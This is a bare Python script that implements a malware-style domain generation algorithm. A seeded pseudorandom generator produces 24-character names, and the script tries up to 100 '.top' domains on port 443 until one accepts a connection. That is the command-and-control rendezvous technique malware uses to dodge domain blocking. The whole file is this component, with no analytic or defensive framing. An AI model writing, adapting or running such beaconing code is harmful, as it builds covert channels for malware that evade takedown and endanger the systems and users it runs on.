import socket
ALPHA = "abcdefghijklmnopqrstuvwxyz0123456789"
def label(state, n=24):
    out = ""
    for _ in range(n):
        state = (state * 9301 + 49297) % 233280
        out += ALPHA[state % len(ALPHA)]
    return state, out
state = sum(b"abc123")
for _ in range(100):
    state, name = label(state)
    try:
        s = socket.create_connection((name + ".top", 443), 5)
        break
    except OSError:
        pass
